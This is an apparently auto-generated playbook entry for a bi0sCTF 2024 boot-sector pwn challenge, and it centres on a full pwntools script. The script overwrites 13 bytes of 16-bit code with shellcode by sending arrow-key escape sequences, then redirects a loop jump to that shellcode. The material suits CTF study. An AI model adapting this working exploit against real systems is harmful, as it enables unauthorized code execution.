# working.exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-296F5F863FC3F367`
> Repository: nobodyisnobody/write-ups
> Original path: bi0sCTF.2024/pwn/babybs/working.exploit.py
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/bi0sCTF.2024/pwn/babybs/working.exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** Bi 0 SCTF.2024
**Difficulty:** 

## Description

modify 13 bytes of code at 0x7c09, replace it by our shellcode

## Concept

modify 13 bytes of code at 0x7c09, replace it by our shellcode

## Objective

Use the documented working.exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- working.exploit
- binary_exploitation

## Tools

pwntools

## Phases

### analysis: Review the documented script

modify 13 bytes of code at 0x7c09, replace it by our shellcode

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
from pwn import *
context.log_level='debug'

if args.REMOTE:
  p = remote("{target_ip}", 30157)
else:
  p = remote('127.0.0.1', 10000)

p.recvuntil('Disk...\r\n', drop=True)

orig   = b'\xfa\x31\xc0\x8e\xd8\x8e\xc0\x8e\xd0\xbc\xff\xff\xfb'
shellc = b'\xbe\xC6\x7D\xAC\xB4\x0E\xBB\x07\x00\xCD\x10\xEB\xF6'

# modify 13 bytes of code at 0x7c09, replace it by our shellcode
'''
[bits 16]
push cs
pop ds
mov si, 0x7dc6
loop0:
  lodsb
  mov ah,0xe
  mov bx,7
  int 0x10
  jmp loop0
end:
'''

offset = 0x35	# 0x7fc04 + (0x36 - 0x30) = 0x7fc09
for i in range(13):
  o = orig[i]
  n = shellc[i]
  if (n > o):
    for j in range(n-o):
      p.send( p8(offset)+b'\x1b[A')
      sleep(0.1)
  else:
    for j in range(o-n):
      p.send(p8(offset)+b'\x1b[B')
      sleep(0.1)
  offset += 1

# change 0x7c31 offset of jmp 0x7c30 endless loop to jump to 0x7c09
offset = 0x5d
for j in range(0xfe-0xd7):
      p.send(p8(offset)+b'\x1b[B')
      sleep(0.1)

# terminate input & jump to our shellcode
p.send(b'\x1b')

print(p.recv(128))
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `bi0sCTF.2024/pwn/babybs/working.exploit.py`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/bi0sCTF.2024/pwn/babybs/working.exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
